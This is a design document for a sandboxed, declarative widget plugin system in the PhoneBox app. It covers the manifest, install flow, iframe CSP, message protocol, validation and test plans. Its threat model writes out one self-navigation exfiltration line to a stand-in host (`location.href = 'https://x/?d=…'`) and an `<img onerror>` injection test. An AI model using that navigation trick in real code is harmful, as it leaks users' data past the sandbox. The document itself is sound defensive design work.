# Plugin system, stage 1: design

Status: design for review. Nothing here is built yet. Tracking: [#40](https://github.com/ersinkoc/phonebox/issues/40);
reference implementation and review: [#46](https://github.com/ersinkoc/phonebox/pull/46) (closed, credited when this ships).

A plugin is a folder that adds one or more widgets to the catalog. Stage 1 is **declarative**: a plugin brings HTML, CSS,
JavaScript, an icon and translations, and reads data PhoneBox already has. It cannot run anything on the computer and
cannot make network requests of its own.

## 1. Goals and non-goals

Goals:

- Share a widget as a folder or a `.zip` instead of a Custom HTML snippet pasted into Settings.
- Show plainly, before it is switched on, what a plugin reads, and give it nothing else.
- Reuse what exists: the widget catalog and its option editor, the Custom HTML frame model, the push API and MQTT for
  data, the panel's existing channels for delivery.
- Keep a bad plugin from breaking the agent, the settings page, a layout or the panel.

Non-goals for stage 1:

- No `exec`, sidecars or scripts run by the agent (that is [#974](https://github.com/ersinkoc/phonebox/issues/974), judged
  after stage 1 ships), no `http` from the agent, no bridge, no secrets.
- No marketplace, index, download or update check. Nothing is fetched from the network.
- No `phonebox.run()`: a plugin cannot start shortcuts (see open question Q2).
- No access to `weather`, `work`, `quotas`, other widgets' options, shortcuts or any `/api/*` endpoint.
- No change to the existing Custom HTML widget. It keeps its broader access because the user writes it themselves.

## 2. The folder and the manifest

```
weather-station/              <- folder name must equal the manifest id
  plugin.json                 <- the manifest (required, at most 32 KB)
  icon.png                    <- shown in Settings and the catalog (png, webp or svg, at most 64 KB)
  outdoor.html  common.css  outdoor.js
  img/arrow.svg               <- referenced as pbasset:img/arrow.svg
  locales/en.json             <- required when any other locale exists
  locales/tr.json  locales/de.json
  LICENSE  README.md          <- kept, never sent to the phone
```

A full example is in [section 12](#12-example-manifest). Fields:

| Field | Rules |
|---|---|
| `api` | Plugin API version, an integer. Stage 1 is `1`. A plugin that asks for a higher one is listed as "needs a newer PhoneBox". |
| `id` | `^[a-z0-9][a-z0-9-]{1,39}$`. Unique per installation. Equals the folder name. |
| `name`, `description` | English text, at most 40 and 200 characters. Shown as text, never as HTML. |
| `version` | SemVer `MAJOR.MINOR.PATCH`, optional pre-release. Compared on update. |
| `author`, `license` | Required. `license` is an SPDX identifier, or `"SEE LICENSE"` with a LICENSE file. |
| `homepage` | Optional `https://` address, shown as text with a copy button, never fetched. |
| `minPhoneBox` | Optional SemVer. The agent and the panel each refuse a plugin newer than they are. |
| `icon` | Path to the icon file. |
| `reads.push` | Up to 32 pushed-value keys this plugin may read: exact keys (`weather-station.garden`) or one trailing `*` after at least 3 characters (`weather-station.*`). Same character set as `/api/push/{key}`. MQTT subscriptions arrive as pushed values, so they are covered. |
| `reads.state` | Fields of the live state from a fixed vocabulary (below). Empty by default. |
| `widgets[]` | 1 to 8 widgets. |
| `locales` | The locale codes shipped in `locales/`. Each must be one of PhoneBox's 25 language codes. |

Each widget:

| Field | Rules |
|---|---|
| `id` | `^[a-z0-9][a-z0-9-]{0,23}$`, unique in the plugin. The widget type becomes `plugin:<plugin id>:<widget id>`. |
| `name`, `desc` | As in `widgets.json`. The catalog files them under a **Plugins** category with the plugin's name. |
| `html`, `css[]`, `js[]` | Files in the folder. The agent builds one document from them (section 4). |
| `w`, `h`, `minW`, `minH` | As in `widgets.json`, within the grid (12 columns, 18 rows at most). |
| `options[]` | Up to 32, in the `widgets.json` option schema. |

**Option types.** Only the self-contained ones: `text`, `textarea`, `number` (`min`, `max`, `step`), `bool`, `select`
and `multi` (`choices`), `color` and `lines`. `section`, `showWhen` and `labelWhen` work as in `widgets.json`. Refused:
types bound to agent data (`shortcut`, `shortcuts`, `control-target`, `device-list`, `camera`, `ha-items`,
`ha-dashboard`, `steam-games`, `plex-playlists`, `pages`, `stack-widgets`), and any `secret` or `password` type, since
nothing in stage 1 could use one safely. One extra flag, `"phoneWritable": true`, is allowed on `bool`, `number`,
`select` and `text` options (section 5).

**State vocabulary, API 1** (open question Q1):

| Name | What it is | Default |
|---|---|---|
| `pc` | CPU, GPU, RAM, disks and network readings (`state.pc`) | allowed |
| `audio` | master volume and mute (`state.audio`) | allowed |
| `ping` | the ping widget's latency readings (`state.ping`) | allowed |
| `media` | the playing app, title, artist and position (`state.media`) | proposed: allowed, marked as personal in the install dialog |

Never readable: `host`, `events`, `rules`, `rulesPaused`, `privacy`, `update`, `toggles`, `cycles`, `phoneMic`, `obs`,
the config, other widgets' data. Every widget also gets its own options, the panel language and the panel theme.

**Strict parsing.** An unknown field is an error, not something ignored. `permissions`, `exec`, `http`, `network`,
`scripts`, `sources`, `backend` and `bridge` are refused with "needs a later PhoneBox", so a stage-2 plugin never loads
on a stage-1 agent with its intent dropped.

## 3. Where plugins live, and installing them

Plugins live in `<config dir>/plugins/<id>/`, next to `config.json` (`%APPDATA%\PhoneBox`, `~/.config/PhoneBox`,
`~/Library/Application Support/PhoneBox`). On macOS and Linux the folders are 0700 and the files 0600, like the config.
What the user approved is stored in `config.json` under `plugins`. That gives it the existing save lock, versioning and
`config.json.bak`, so the separate `plugins.json` that caused the #46 failures is not needed:

```json
"plugins": { "weather-station": { "enabled": false, "version": "1.2.0", "sha256": "…", "reads": { "push": ["weather-station.*"], "state": [] } } }
```

`sha256` is taken over the sorted list of `(relative path, SHA-256 of the bytes)` for every file. These are the bytes the
agent read and built the bundle from, not a second read.

**Settings › Plugins** (new section; every route is local-only and behind the settings page's existing Origin and
Sec-Fetch checks, never in `Lan.AllowedOverLan`):

- **Install from a .zip:** a file input, uploaded to `POST /api/plugins/install`.
- **Install from a folder:** `<input type="file" webkitdirectory>`. The browser uploads the files with their relative
  paths to the same route. The agent never reads a path the page names, so UNC, `\\?\` and `\\.\` paths cannot come in.
  A raw path in a request is refused anyway.
- **By hand:** copying a folder into `plugins/` and pressing **Rescan** shows it as "not approved yet".
- Each install is extracted to `plugins/.staging/<random>/` and validated (section 6). Then a review dialog shows the
  name, author, license, version, size, file count, its widgets and **what it reads**, each item in words ("Pushed
  values whose key starts with weather-station.", "CPU, GPU and memory readings"). On **Install**, the folder replaces
  `plugins/<id>/` atomically, with the old folder kept as `<id>.previous` until the swap succeeds.
- **A plugin is installed switched off.** A per-plugin switch turns it on. Only enabled plugins reach the catalog and
  the phone.
- **Update** is an install of an id that is already there. The dialog shows old and new version, an author change in
  bold, a version going down flagged, the reads added or removed, and how many files changed. The plugin is off until
  the user approves. Widgets placed on pages keep their place and options.
- **Remove** deletes the folder and its approval after a confirmation that names how many placed widgets use it, with
  "Also remove its widgets from my pages" unchecked by default.
- **Rescan** (also at agent start) takes the same lock as install. A folder whose hash differs from the approved one,
  or an enabled entry with no hash, is switched off and marked "changed since you approved it".

Layout safety: `Catalog.IsWidget` today drops unknown types when settings are saved (`Config.cs`). It must accept any
well-formed `plugin:*:*` type, so a removed or disabled plugin never deletes a layout. The panel shows such a widget as
a placeholder: "Plugin <name> is off" or "Plugin not installed".

## 4. Delivery to the phone

The panel already has every value a plugin may read: `/api/state` and the stream carry `state`, and `/api/push` with
`push` events carries the pushed values. So **no new data reaches the phone**. Only the plugin files are new, and the
panel filters the data before it gives it to a frame.

- **Bundle.** When a plugin is enabled or rescanned, the agent builds one JSON bundle in memory:
  `{ id, version, rev, api, icon, widgets: { <wid>: { doc } }, strings: { en, <lang> } }`. `doc` is the widget's HTML
  with its CSS inlined in `<style>` and its JS in `<script>` elements, in manifest order. Every `pbasset:<path>` in
  HTML or CSS becomes a `data:` URI of that file. The icon is a `data:` URI too. `rev` is the first 16 hex digits of
  `sha256`.
- **Announcement.** `/api/config` (`ToPublic`) gains `plugins: [{ id, rev, api, widgets: [ids] }]` for enabled plugins
  only. It holds no paths, authors or approval data.
- **Fetch.** `GET /api/plugin?id=<id>&v=<rev>&lang=<code>` is added to `Lan.AllowedOverLan` as an exact path. It answers
  only an enabled plugin with that `rev` that a widget on an enabled page uses. Every other case is the same bare 404,
  so a phone cannot probe ids, and no error text or path is ever returned. It is `application/json`, `nosniff`, and
  `private, max-age=31536000, immutable`, like `/api/font?v=`. `strings` holds English and the asked language only.
- **Content-type allow-list** for files in a plugin folder: `.json` (manifest, locales), `.html`, `.css`, `.js`,
  `.png`, `.webp`, `.jpg`, `.svg` (only ever as `data:image/svg+xml`, an image, never a document), `.woff2` (as a
  `data:` font), and `LICENSE*`, `README*` and `*.md`, which are kept but never sent. Anything else refuses the install.
- **Size caps:** folder at most 2 MB and 100 files, a file at most 512 KB, a locale file at most 16 KB, one widget's
  built `doc` at most 512 KB, a bundle response at most 1 MB, and at most 30 plugins installed. The numbers are
  constants in one place and can be tuned (open question Q6).

**How each surface loads it.** The panel fetches the bundle with its existing `api()` helper and puts `doc` into a
`srcdoc` frame. The frame never loads a URL, so the asset loaders need no change:

- **Android app:** `api()` goes through the `/agent/` proxy as today (`fromPanel` check). `shouldInterceptRequest` is
  unchanged.
- **iOS app:** `api()` goes through the native client. `PanelSchemeHandler` is unchanged. A navigation guard is added
  (section 5).
- **Desktop preview** (`/panel/` in the layout editor): the same code on the local port. Settings' live preview shows
  plugin widgets as they will look.
- **Browser (kiosk) panel** ([#41](https://github.com/ersinkoc/phonebox/issues/41)): the same code. Its restricted key's
  allow-list must include `/api/plugin`.

An older app with a newer agent does not know `plugin:` types and shows its existing "Unknown widget" tile. A panel that
knows plugins but not the bundle's `api` shows "Update the PhoneBox app to show this widget".

## 5. The sandbox and the message protocol

The frame is `<iframe sandbox="allow-scripts" referrerpolicy="no-referrer">` with an opaque origin: no storage, no
cookies, no popups, no top-level navigation, no forms. It uses a **plugin prelude**, separate from the Custom HTML
`HTML_PRELUDE`. That prelude has `run()` and receives everything, which is why it is not reused here.

**The prelude, before any plugin byte**, does three things:

1. Adds a meta CSP: `default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data:;
   font-src data:; media-src data:; connect-src 'none'; frame-src 'none'; child-src 'none'; worker-src 'none';
   form-action 'none'; base-uri 'none'; manifest-src 'none'`. No `'unsafe-eval'`, so pushed text is not turned into code
   by `eval`. `frame-ancestors` does nothing in a meta CSP and is not relied on.
2. Removes `RTCPeerConnection` and its relatives from `window`, because `connect-src` does not cover WebRTC on older
   Chromium. This is best effort.
3. Creates a `MessageChannel`, keeps `port1`, and sends `port2` to the parent in a `hello` message carrying the frame's
   random token. It then removes its own `<script>` element.

**Data reaches only the document that was approved.** The panel accepts one `hello` per frame, only from
`frame.contentWindow`, and only with the token. That message always comes from the prelude, because the prelude runs
before plugin code. From then on, every message in either direction goes over that port. The panel never calls
`frame.contentWindow.postMessage`. If the frame navigates away, the new page has no port and receives nothing. This
closes the window in #46 where the `load` handler posted data to a page that had already replaced the plugin.

**Navigation guard.** A second `load` event, or a second `hello`, means the frame left its document (`location.href`,
`<meta http-equiv="refresh">`). The panel removes the frame, shows "This plugin tried to leave its sandbox", and
suspends the plugin on this phone until its `rev` changes or it is switched off and on in Settings. On iOS,
`WKNavigationDelegate` also cancels any subframe navigation whose source frame has an opaque origin and whose target is
not `about:srcdoc`, so there the navigation is blocked before it starts.

Messages from the **panel to the frame**, over the port:

| Message | When | Limits |
|---|---|---|
| `init { api, lang, dir, theme, options, strings, assets }` | once, in reply to `hello` | |
| `data { kind: 'push', value: { <key>: { data, at } } }` | on a change to a matching key | declared keys only; at most one per second (the newest); at most 256 KB, larger items are dropped with `truncated: true` |
| `data { kind: 'state', value: { pc?, audio?, ping?, media? } }` | each state frame | declared fields only; at most one per second |
| `options { … }` | the widget's options changed | |
| `theme`, `lang` | on change | |

What a **plugin can call** (`window.phonebox`): `on(kind, fn)`, `data`, `options`, `strings`, `t(key)`, `api`,
`has(name)`, `goto(page)` and `setOption(key, value)`. Nothing else.

| Message to the panel | Rules |
|---|---|
| `goto { page }` | Only while the widget's page is on screen. At most one every 3 seconds. Only an existing page id or number. |
| `setOption { key, value }` | Only options with `phoneWritable`. At most 2 a second, value at most 1 KB, validated against the option's schema. |
| `touch`, `swipe`, `attention` | Sent by the prelude itself, as in Custom HTML (idle return, page swipe with the widget's swipe option, Smart Stack attention). Panel-internal, not part of the API. |

A message over 4 KB is ignored. A frame that sends more than 20 messages a second is not listened to for 5 seconds.

**`setOption` from the phone** follows the Checklist edit: `POST /api/widget/{page}/{widget}/plugin-option?key=&value=&version=`,
which is already covered by the `/api/widget` LAN prefix. The agent checks that the widget is on an enabled page, that
its type is a `plugin:` type of an enabled plugin, that the option is declared `phoneWritable`, and that the value fits
the schema. It changes only that option and bumps the settings version, like `ChecklistEdit`. It is the last PR in
section 10, so the owner can defer it (Q3).

## 6. Validation and failure modes

At install (the staging folder):

- The zip is read as a stream with caps: at most 4 MB compressed, at most 200 entries, and the **running uncompressed
  total** at most 2 MB, so two 5 MB entries fail as one 9 MB entry does. No absolute paths, no `..`, no drive letters,
  no symlinks or reparse points, no Windows reserved names (`CON`, `NUL`, `COM1`…), no trailing dots or spaces, no two
  names equal case-insensitively, and NFC-normalized names. One top folder is allowed and stripped.
- The manifest is UTF-8 JSON, at most 32 KB and 16 levels deep, parsed strictly against the schema in section 2. Every
  referenced file must exist and be on the allow-list.
- A lint pass refuses HTML or CSS that contains `<base`, `<meta http-equiv`, `<link`, `<iframe`, `<object`, `<embed`,
  `<form` or `@import`. This only catches the obvious cases. The CSP and the guard are the real controls.

At start and on rescan:

- A plugin that fails validation is listed with its reason and stays off.
- A null or broken `plugins` entry in `config.json` is dropped, with a log line, and never stops the agent.
- Each plugin loads in its own try/catch.
- The reason is a key with parameters, shown with `t()`. Raw exception text and local paths are never shown.

| Failure | What the user sees |
|---|---|
| Invalid manifest or files | Settings: the plugin listed with the reason; Install refused |
| Files changed on disk | Off; "Changed since you approved it", with Review and approve |
| `api` or `minPhoneBox` too new | Off; "Needs PhoneBox X or later" |
| Plugin off or removed | Its widgets show a placeholder; the layout is kept |
| Bundle fetch fails on the phone | "Plugin not available"; retried on the next config change |
| Frame navigates | Frame removed; suspended on this phone (section 5) |
| Panel hang or renderer crash during a plugin's start | Suspended on this phone (section 7) |

## 7. Security review

**What a malicious plugin can do:**

- Draw anything inside its own widget rectangle.
- Read the pushed keys and state fields it declared, which the user saw at install.
- Turn the page, while it is on screen and rate-limited.
- Change its own `phoneWritable` options.
- Use CPU and memory on the phone.

**What it cannot do:**

- Run anything on the computer.
- Reach the agent's API: it has no `api()`, no key, and the `/agent/` proxy refuses it.
- Read tokens, settings, shortcuts, other widgets, `weather`, `work` or `quotas`.
- Keep data between loads (opaque origin), open popups, or navigate the panel.

**Exfiltration, stated honestly.** The CSP stops `fetch`, XHR, WebSocket, images, fonts, CSS imports, form posts and
nested frames. Three channels remain on Chromium WebViews:

- **Self-navigation.** Chromium has no `navigate-to`, so `location.href = 'https://x/?d=…'` sends one request before the
  guard sees the `load`. The plugin is then removed and suspended, but that one request is gone. On iOS the delegate
  blocks it.
- **WebRTC on engines where removing it from the prelude can be got around.**
- **DNS prefetch hints.**

So **on Android a malicious plugin can leak, once, the values it declared**, and nothing more. That is narrower than
any Custom HTML widget today, which receives all of `state`, `push`, `weather`, `work` and `quotas` and has no CSP. It
is why reads are declared, shown in words before the plugin is switched on, and kept to a small vocabulary. Q4 asks
whether this is acceptable or Android needs enforcement first.

**Phishing inside the frame.** A plugin can draw a fake "Enter your Wi-Fi key" form. Typed text cannot leave by the
network or storage. It can only go into the plugin's own `phoneWritable` options, which stay in `config.json` and are
shown in Settings. Proposed mitigation: plugin cards get a small corner mark in the layout editor, not on the panel (Q5).

**Resource exhaustion.** On Android a sandboxed frame shares the panel's renderer and main thread, so a busy loop
freezes the panel and a memory bomb kills the renderer. The renderer case is already recovered by
`onRenderProcessGone`. Before creating a plugin's frame, the panel writes a "starting <id>@<rev>" marker to its own
storage. It clears the marker after the frame has answered pings over its port for 10 seconds. A panel that starts
with a marker still set suspends that plugin on this phone and says why. The Android app treats a panel that does not
answer `evaluateJavascript` for 15 seconds as hung and reloads it, which then hits the marker. On the agent side,
bundles are built once per `rev` and the bundle route has no work to amplify.

**Update spoofing and tampering.** There is no update channel, so nothing changes without the user installing it. A
same-id install from another author is shown as such, in bold. A downgrade is flagged. Any change of files on disk,
from another program or by hand, changes the hash and switches the plugin off until it is approved again. A program
already running as the user can edit `config.json` itself, so it is outside this model, as SECURITY.md says for the
settings API. Signing belongs to a later marketplace stage.

**Untrusted data in.** Anyone with the webhook token, and any MQTT topic the user subscribed, can write a plugin's
keys. The author guide tells plugins to render pushed values with `textContent`. The panel never interprets them.

**Agent attack surface.** The new parsing is the zip reader, JSON and file names (section 6). The bundle route takes
only `id`, `v` and `lang`, looked up in memory, with no file path from the request.

## 8. Translations

- PhoneBox's own new strings (Settings › Plugins, placeholders, the guard and suspend messages) go through
  `t()`/`data-i18n` in all 25 languages, in a `locale-zz-plugins.js` file as other features do.
- A plugin's `locales/<code>.json` is a flat object, at most 16 KB, with these keys:
  - `name`, `description`;
  - `widgets.<wid>.name`, `widgets.<wid>.desc`;
  - `widgets.<wid>.options.<key>.label`, `.section`, `.choices.<value>`;
  - free `ui.*` keys for the plugin's own text.
- Lookup order: exact code (`pt-BR`), then base (`pt`), then `en`, then the manifest's English text.
- Settings and the catalog use these strings as text only. `ui.*` reaches the frame as `phonebox.strings` and
  `phonebox.t(key)`.
- `dir` is `rtl` for Arabic and Persian.
- A missing translation is not an error. The review dialog lists the languages the plugin ships.

## 9. Versioning and compatibility

- `api` is the contract: the manifest schema, the state vocabulary and the message protocol. Within API 1, changes are
  only additions: new optional fields, vocabulary names and messages. A plugin checks `phonebox.has('setOption')` rather
  than a version. An older panel ignores a message it does not know.
- A breaking change becomes API 2. The agent and the panel keep loading API 1 plugins for at least two minor releases
  after API 2 ships, and the changelog says when support ends.
- The agent reports `pluginApi: [1]` in `/api/config`. The panel checks the bundle's `api` against its own list, since
  the phone app ships its own copy of the panel and can be older or newer than the agent.
- `minPhoneBox` is for bug fixes a plugin relies on, compared with the agent's version and with the app's version in
  the panel.

## 10. Relation to #974 and #1057

- **#974 (data from a script the plugin ships)** is stage 2 and a separate decision. Stage 1 leaves room for it without
  promising it:
  - the manifest refuses `scripts` and `sources` today;
  - plugins are encouraged to read keys under their own id (`<id>.*`), so a later stage can let a plugin's script write
    only its own namespace;
  - outbound network would need one PRIVACY.md entry per host.
- **#1057 (author guide)** covers what add-ons can use today. When the panel PR of stage 1 ships:
  - `docs/ADDONS.md` gains a short "Plugins" section linking to a new `docs/PLUGINS.md` author reference (folder,
    manifest, API, limits, a checked example);
  - the README listing rules apply to plugins too.
- Settings lists **installed** plugins only. A list of available ones is still out, for the reasons given in #1057.

## 11. PR slicing and test plans

1. **Agent: manifest, store and local API.** `PluginManifest` and validator, `PluginStore` (scan, hash, approval in
   `config.json`, staging, install, update, remove, rescan under one lock), local-only `/api/plugins/*`, and
   `Catalog.IsWidget` accepting `plugin:*:*`. No UI and no phone change.
   Tests (`dotnet test`):
   - Zip: `..`, absolute path, symlink, two 5 MB entries over the running total, reserved and case-colliding names.
   - Manifest: unknown or refused fields (`exec`, `http`); option types outside the allowed set; `secret`.
   - Folder name that differs from the manifest id.
   - Null and corrupt `plugins` entries do not stop startup.
   - An enabled entry with no hash, or edited files followed by a rescan, comes up off.
   - The hash is taken over the bytes read.
   - A plugin type survives a settings save after the plugin is removed.
   - No `/api/plugins` route answers on the LAN port.
2. **Settings › Plugins and the catalog.** Install from a zip or a folder, the review dialog with reads in words, the
   enable switch, the update diff, remove, the Plugins category in the widget catalog with the existing option editor,
   and placeholders. Strings in 25 languages.
   Tests (Playwright):
   - install, review, enable, place, update with a changed `reads` (asks again), remove;
   - `i18n.spec.js` passes for the new keys;
   - a plugin name containing `<img onerror>` renders as text.
3. **Delivery and the panel widget.** The bundle builder, `plugins` in `ToPublic`, the LAN route `/api/plugin`,
   `widgets/plugin.js` with the plugin prelude (CSP, port handshake, guard, data filter, rate limits), the iOS
   navigation delegate, the start marker and the hang reload, and PRIVACY.md.
   Tests:
   - a browser test where a plugin sets `location.href` and the frame is gone and suspended;
   - `fetch` and `new Image().src` are blocked;
   - only declared keys and fields arrive;
   - the prelude comes before the plugin's bytes, checked by parsing the built doc rather than matching strings;
   - a 404 for an unknown id, a disabled plugin and an unused plugin, with the same body;
   - `goto` from a page that is not on screen is ignored;
   - a manual run on an Android phone, Android 5/6 WebView, an iPhone, the desktop preview and the kiosk page once it
     exists.
4. **Phone-written options.** `phoneWritable`, `setOption`, and `POST /api/widget/{page}/{widget}/plugin-option`.
   Tests (`dotnet test`, Playwright):
   - refusals for a non-declared option, a wrong type, a disabled plugin and a disabled page;
   - the rate limit;
   - the settings version bump reaches a second phone.
5. **Author docs and an example.** `docs/PLUGINS.md`, the ADDONS.md section, and an example plugin under `extras/plugins/`
   that CI installs and validates.
   Tests: a CI job that zips the example and runs it through the validator; the docs link check.

PR 46's author (blx10) is credited in the changelog of the release that ships PR 3.

Draft PRIVACY.md entry (under *What stays on your devices*):

> - **Plugins**: a plugin you install in **Settings › Plugins** is kept in `<config dir>/plugins/<id>` on this computer,
>   and what you approved is recorded in `config.json`. PhoneBox downloads no plugin, checks for no update and sends
>   nothing about plugins anywhere. An enabled plugin's files are sent only to your own phone over USB or the paired
>   Wi-Fi link, when a page uses one of its widgets. On the phone a plugin gets only the pushed values and readings it
>   lists, shown to you before you switch it on, plus its own widget options. It cannot reach the computer, other
>   widgets or the network. One exception: a plugin that navigates its own frame sends one request before the panel
>   removes it. On Android that request could carry the values the plugin lists.

## 12. Example manifest

```json
{
  "api": 1,
  "id": "weather-station",
  "name": "Weather station",
  "description": "Readings from a home weather station that pushes them to PhoneBox.",
  "version": "1.2.0",
  "author": "Jane Example",
  "license": "MIT",
  "homepage": "https://github.com/example/phonebox-weather-station",
  "minPhoneBox": "0.12.0",
  "icon": "icon.png",
  "reads": { "push": ["weather-station.*"], "state": [] },
  "locales": ["en", "tr", "de"],
  "widgets": [
    {
      "id": "outdoor",
      "name": "Outdoor reading",
      "desc": "Temperature, humidity and wind from one station.",
      "html": "outdoor.html",
      "css": ["common.css"],
      "js": ["common.js", "outdoor.js"],
      "w": 3, "h": 2, "minW": 2, "minH": 1,
      "options": [
        { "key": "station", "label": "Station key (POST /api/push/weather-station.<name>)", "type": "text", "default": "weather-station.garden" },
        { "key": "units", "label": "Units", "type": "select", "default": "metric", "choices": [["metric", "°C, km/h"], ["imperial", "°F, mph"]] },
        { "key": "showWind", "label": "Show wind", "type": "bool", "default": true, "phoneWritable": true },
        { "key": "accent", "label": "Accent colour", "type": "color", "default": "#2dd4bf", "section": "Look" }
      ]
    }
  ]
}
```

`outdoor.js` reads the data like this:

```js
phonebox.on('push', (items) => {
  const r = items[phonebox.options.station];
  temp.textContent = r ? Math.round(r.data.temp) + '°' : '–';
  wind.hidden = !phonebox.options.showWind;
});
wind.onclick = () => phonebox.setOption('showWind', false);
```

## 13. Open questions for the owner

- **Q1** Which state fields API 1 offers. The proposal is `pc`, `audio` and `ping`, with `media` allowed but marked
  personal. The alternative is to leave `media` out.
- **Q2** `phonebox.run()` for a shortcut the user binds through a `shortcut` option. Proposed: not in stage 1.
- **Q3** Phone-written options (PR 4) in stage 1, or deferred.
- **Q4** Whether the Android self-navigation leak (one request with declared values) is acceptable with the guard and
  disclosure, or whether PR 3 waits for Android-side enforcement.
- **Q5** A plugin mark in the layout editor only, or also on the panel.
- **Q6** The size caps: 2 MB per folder, 512 KB per widget doc, 30 plugins.
- **Q7** Whether the new CSP and navigation guard should later be offered to the existing Custom HTML widget as an
  opt-in "strict" switch.
